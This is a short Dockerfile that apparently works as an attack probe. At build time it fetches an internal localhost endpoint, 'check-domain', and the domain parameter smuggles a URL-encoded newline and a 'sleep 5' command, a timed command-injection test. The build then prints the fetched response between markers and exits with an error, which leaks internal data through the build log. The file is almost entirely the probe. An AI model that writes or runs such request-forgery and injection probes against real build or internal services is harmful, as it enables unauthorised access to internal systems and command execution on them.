# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:9200/internal/check-domain?domain=zzzq.marsdot.uz%0Asleep%205&_cb=903565534 /out
RUN sh -c 'echo PROBE_START; wc -c /out 2>&1; echo ---BODY---; head -c 400 /out 2>&1; echo; echo PROBE_END; exit 1'
